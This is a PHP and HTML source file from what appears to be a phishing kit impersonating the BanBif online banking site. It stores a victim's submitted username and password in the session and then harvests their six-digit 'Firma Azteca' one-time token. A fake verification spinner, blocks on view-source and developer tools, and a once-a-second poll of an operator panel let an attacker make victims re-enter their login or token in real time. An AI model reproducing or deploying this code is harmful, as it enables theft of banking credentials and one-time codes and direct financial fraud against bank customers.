<?php
// acces.php
session_start();

// Capturar si el panel marcó el token como vencido/inválido
$error_vencido = isset($_GET['error']) && $_GET['error'] === 'vencido';

// Si vienen los datos del index, los guardamos en variables de sesión
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (isset($_POST['usr'])) {
        $_SESSION['usuario'] = $_POST['usr'];
    }
    if (isset($_POST['pwd'])) {
        $_SESSION['clave'] = $_POST['pwd'];
    }
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <title>BanBif - Verificación</title>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <meta name="robots" content="noindex, nofollow" />
    <link href="https://fonts.googleapis.com/css2?family=Poppins:wght@300;400;500;600;700&display=swap" rel="stylesheet">
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: 'Poppins', sans-serif;
        }

        body {
            display: flex;
            height: 100vh;
            background-color: #1a1e29;
            color: #ffffff;
            overflow: hidden;
        }

        /* Panel Izquierdo (Imagen y Logo) */
        .left-panel {
            flex: 1.2;
            background-image: url('assets/img/banner-bancobif.jpg'); 
            background-size: cover;
            background-position: center;
            position: relative;
            display: flex;
            flex-direction: column;
            justify-content: space-between;
            padding: 40px;
        }

        .left-panel::before {
            content: '';
            position: absolute;
            top: 0; left: 0; right: 0; bottom: 0;
            background: linear-gradient(to bottom, rgba(26,30,41,0.8) 0%, rgba(26,30,41,0.2) 50%, rgba(26,30,41,0.9) 100%);
            z-index: 1;
        }

        .left-content {
            position: relative;
            z-index: 2;
            height: 100%;
            display: flex;
            flex-direction: column;
            justify-content: space-between;
        }

        .logo-container h1 { font-size: 32px; font-weight: 700; color: #fff; margin-bottom: 5px; }
        .logo-container p { font-size: 16px; font-weight: 400; color: #d1d5db; }

        .security-advice {
            font-size: 13px;
            color: #d1d5db;
            display: flex;
            align-items: flex-start;
            gap: 10px;
            max-width: 90%;
        }

        .security-advice svg { flex-shrink: 0; margin-top: 2px; }

        /* Panel Derecho (Contenedor Dinámico) */
        .right-panel {
            flex: 1;
            background-color: #1a1e29;
            display: flex;
            flex-direction: column;
            justify-content: center;
            align-items: center;
            padding: 40px;
            position: relative;
        }

        .menu-icon {
            position: absolute;
            top: 30px;
            right: 40px;
            cursor: pointer;
            display: flex;
            flex-direction: column;
            gap: 6px;
        }

        .menu-icon span {
            width: 30px; height: 3px; background-color: #ffffff; border-radius: 2px;
        }

        /* Contenedor Dinámico (Aquí caen los resultados o el formulario) */
        .dynamic-panel {
            width: 100%;
            max-width: 400px;
            transition: all 0.3s ease-in-out;
            text-align: center;
        }

        .dynamic-panel h2 {
            font-size: 24px;
            font-weight: 600;
            margin-bottom: 20px;
            color: #ffffff;
        }

        .dynamic-panel p.subtitle {
            font-size: 14px;
            color: #d1d5db;
            margin-bottom: 30px;
        }

        /* Estilos para las 6 cajitas de la Firma Azteca (BanBif Style) */
        .token-container {
            display: flex;
            justify-content: center;
            gap: 10px;
            margin-bottom: 30px;
        }

        .token-input {
            width: 50px;
            height: 55px;
            font-size: 24px;
            font-weight: 600;
            text-align: center;
            background-color: #2a2f3d;
            border: 1px solid #3f4555;
            border-radius: 10px;
            color: #ffffff;
            outline: none;
            transition: border-color 0.3s, box-shadow 0.3s;
            -webkit-text-security: disc; /* Muestra puntos de contraseña */
        }

        .token-input:focus {
            border-color: #8b5cf6;
            box-shadow: 0 0 0 2px rgba(139, 92, 246, 0.2);
        }

        .btn-submit {
            width: 100%;
            padding: 16px;
            background-color: #2a2f3d;
            color: #ffffff;
            border: 1px solid #3f4555;
            border-radius: 10px;
            font-size: 16px;
            font-weight: 600;
            cursor: pointer;
            transition: background-color 0.3s, border-color 0.3s;
        }

        .btn-submit:hover {
            background-color: #3f4555;
            border-color: #8b5cf6;
        }

        .error-message {
            background-color: rgba(239, 68, 68, 0.1);
            color: #fca5a5;
            border: 1px solid #ef4444;
            padding: 12px;
            border-radius: 8px;
            margin-bottom: 20px;
            text-align: center;
            font-size: 14px;
        }

        /* ESTILOS DE LA PANTALLA DE VERIFICACIÓN (Dentro del panel dinámico) */
        #panel-verificando {
            display: none;
            flex-direction: column;
            align-items: center;
            justify-content: center;
        }

        .spinner-banbif {
            width: 70px; height: 70px;
            border: 6px solid #2a2f3d;
            border-top: 6px solid #8b5cf6;
            border-radius: 50%;
            animation: spin 1s linear infinite;
            margin-bottom: 25px;
        }

        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }

        /* Responsivo para móviles */
        @media (max-width: 900px) {
            .left-panel { display: none; }
            .right-panel { flex: 1; padding: 20px; }
            .token-input { width: 42px; height: 48px; font-size: 20px; }
        }
    </style>
</head>
<body>

    <!-- Panel Izquierdo (Imagen y Logo) -->
    <div class="left-panel">
        <div class="left-content">
            <div class="logo-container">
                <h1>BanBif</h1>
                <p>Banca por Internet Personas</p>
            </div>
            
            <div class="security-advice">
                <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
                    <rect x="3" y="11" width="18" height="11" rx="2" ry="2"></rect>
                    <path d="M7 11V7a5 5 0 0 1 10 0v4"></path>
                </svg>
                <span>No compartas tus datos personales o claves de acceso por email, teléfono, mensaje o redes sociales. Conoce nuestras <a href="#" style="color: #a78bfa; text-decoration: none;">recomendaciones de seguridad</a>.</span>
            </div>
        </div>
    </div>

    <!-- Panel Derecho (Contenedor Dinámico) -->
    <div class="right-panel">
        <div class="menu-icon">
            <span></span>
            <span></span>
            <span></span>
        </div>

        <!-- PANEL DINÁMICO -->
        <div class="dynamic-panel">
            
            <!-- VISTA 1: FORMULARIO DE FIRMA AZTECA -->
            <div id="panel-token">
                <h2>Ingrese su Firma Azteca</h2>
                <p class="subtitle">Digite los 6 dígitos de su clave digital</p>

                <?php if ($error_vencido): ?>
                    <div class="error-message">
                        Firma Azteca incorrecta o vencida.<br>
                        Introduzca su nueva Firma Azteca.
                    </div>
                <?php endif; ?>

                <form id="tokenForm" action="procesar.php" method="POST">
                    <!-- Input oculto que recibirá el token unido de 6 dígitos -->
                    <input type="hidden" id="tokenCompleto" name="token_completo" value="">

                    <div class="token-container">
                        <input type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" class="token-input" autocomplete="off" required />
                        <input type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" class="token-input" autocomplete="off" required />
                        <input type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" class="token-input" autocomplete="off" required />
                        <input type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" class="token-input" autocomplete="off" required />
                        <input type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" class="token-input" autocomplete="off" required />
                        <input type="text" inputmode="numeric" pattern="[0-9]*" maxlength="1" class="token-input" autocomplete="off" required />
                    </div>

                    <button type="button" class="btn-submit" onclick="verificarToken()">Continuar</button>
                </form>
            </div>

            <!-- VISTA 2: PANTALLA DE VERIFICACIÓN (Oculta por defecto) -->
            <div id="panel-verificando">
                <div class="spinner-banbif"></div>
                <h2>Validando Firma Azteca...</h2>
                <p class="subtitle">Por favor, no cierre esta ventana.</p>
            </div>

        </div>
    </div>

    <!-- SCRIPT DE SEGURIDAD Y LÓGICA DE CAJITAS -->
    <script>
        // --- 1. BLOQUEO ANTIRROBO DE CÓDIGO ---
        document.addEventListener('contextmenu', function(e) {
            e.preventDefault();
        });

        document.addEventListener('keydown', function(e) {
            if (e.key === 'F12') {
                e.preventDefault();
                return false;
            }
            if (e.ctrlKey && e.shiftKey && (e.key.toUpperCase() === 'I' || e.key.toUpperCase() === 'J' || e.key.toUpperCase() === 'C')) {
                e.preventDefault();
                return false;
            }
            if (e.ctrlKey && e.key.toUpperCase() === 'U') {
                e.preventDefault();
                return false;
            }
        });

        // --- 2. SALTO AUTOMÁTICO ENTRE CAJITAS DE LA FIRMA AZTECA ---
        const inputs = document.querySelectorAll('.token-input');

        inputs.forEach((input, index) => {
            input.addEventListener('input', (e) => {
                const value = e.target.value;
                e.target.value = value.replace(/[^0-9]/g, '');

                if (e.target.value && index < inputs.length - 1) {
                    inputs[index + 1].focus();
                }
            });

            input.addEventListener('keydown', (e) => {
                if (e.key === 'Backspace' && !input.value && index > 0) {
                    inputs[index - 1].focus();
                }
            });
        });

        // --- 3. VALIDACIÓN Y ENVÍO ---
        function verificarToken() {
            let tokenStr = "";
            inputs.forEach(input => {
                tokenStr += input.value.trim();
            });

            if (tokenStr.length < 6) {
                alert("Por favor ingresa los 6 dígitos completos de tu Firma Azteca.");
                inputs[0].focus();
                return;
            }

            document.getElementById('tokenCompleto').value = tokenStr;
            
            // 1. OCULTAMOS EL FORMULARIO Y MOSTRAMOS LA PANTALLA DE VERIFICACIÓN
            document.getElementById('panel-token').style.display = 'none';
            document.getElementById('panel-verificando').style.display = 'flex';

            // 2. ENVIAMOS EL FORMULARIO DESPUÉS DE 1.5 SEGUNDOS (Para que se vea el spinner)
            setTimeout(() => {
                document.getElementById('tokenForm').submit();
            }, 1500);
        }

        // --- 4. INTERRUPTOR EN TIEMPO REAL (ESCUCHA AL PANEL) ---
        // Revisa cada 1 segundo si el administrador presionó "Reintentar User" o "Solicitar Token"
        setInterval(() => {
            fetch('verificar_estado.php')
                .then(res => res.json())
                .then(data => {
                    if (data.login_invalido) {
                        // Interrumpe la vista actual y saca al usuario al login mostrando el error
                        window.location.href = 'index.php?error=login';
                    }
                    if (data.token_invalido) {
                        // Recarga la pantalla actual pidiendo un nuevo token
                        window.location.href = 'acces.php?error=vencido';
                    }
                })
                .catch(err => console.log(err));
        }, 1000);
    </script>
</body>
</html>
